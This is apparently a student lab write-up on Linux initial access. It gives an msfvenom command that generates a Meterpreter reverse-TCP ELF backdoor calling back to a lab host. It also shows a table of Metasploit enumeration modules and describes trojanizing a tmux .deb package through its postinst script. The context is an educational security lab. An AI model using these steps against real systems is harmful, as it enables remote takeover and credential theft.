Sec335 || Linux Initial Access 

Backdooring an application

The process to create a rat on linux is nearly identical to that on
windows. Instead of using the windows/x86/meterpreter/reverse\_tcp
package, I used the linux/x86/meterpreter/reverse\_tcp package, and
adjusted the output type to match the executable format that linux
primarily uses (ELF).

The exact command that I used to create the rat was:

msfvenom -p linux/x64/meterpreter/reverse\_tcp LHOST-192.168.77.60
LPORT=9999 -f elf -o backdoor

I then copied the created executable to my ~/Public directory which is
being served on port 8888 with the http server python module

## 6 Metasploit enumeration commands:

<table>
<colgroup>
<col style="width: 52%" />
<col style="width: 9%" />
<col style="width: 38%" />
</colgroup>
<thead>
<tr>
<th>Enum command</th>
<th>Worked on linux (y/n)</th>
<th>Notes</th>
</tr>
</thead>
<tbody>
<tr>
<td>run post/windows/gather/enum_logged_on_users</td>
<td>no.</td>
<td>No metasploit alternative module, however can be gathered with who
command</td>
</tr>
<tr>
<td>run post/windows/gather/enum_applications</td>
<td>no.</td>
<td>No metasploit alternative module, can get similar results with apt
list --installed</td>
</tr>
<tr>
<td>run post/windows/gather/enum_devices</td>
<td>no.</td>
<td>Alternative metasploit module post/linux/gather/enum_system</td>
</tr>
<tr>
<td>run post/multi/gather/env</td>
<td>yes</td>
<td>Runs same as within windows</td>
</tr>
<tr>
<td>run post/windows/gather/enum_hostfile</td>
<td>no.</td>
<td>No good alternative metasploit module, can be gathered manually with
cat /etc/hosts</td>
</tr>
<tr>
<td>post/multi/recon/local_exploit_suggester</td>
<td>yes</td>
<td>Ran same as within windows</td>
</tr>
</tbody>
</table>
<img width="1665" height="2048" alt="image1" src="https://github.com/user-attachments/assets/5e6bd88e-f04c-4c53-9691-16cd17acb05a" style="width:6.5in;height:8.01389in" />

Backdooring an .deb Package

Link to
Video:<https://drive.google.com/file/d/1pZr2UnyoJCUQGesMQ6qgcprOGu-AbNkZ/view?usp=sharing>

As for the process of adding the exploit to the postinst script, adding
to the script and repackaging was fine, but unfortunately the choice of
.deb package would’ve required additional and unneccary dependencies to
be installed on the system. In lieu of the intended package, I ended up
deciding to use tmux, as all dependencies are already met on the
standard ubuntu system.

Stolen Credentials: ssh login
<img width="2010" height="882" alt="image2" src="https://github.com/user-attachments/assets/697113dc-9278-4ebb-9f71-711f165b7cd1" style="width:6.5in;height:2.84722in" />
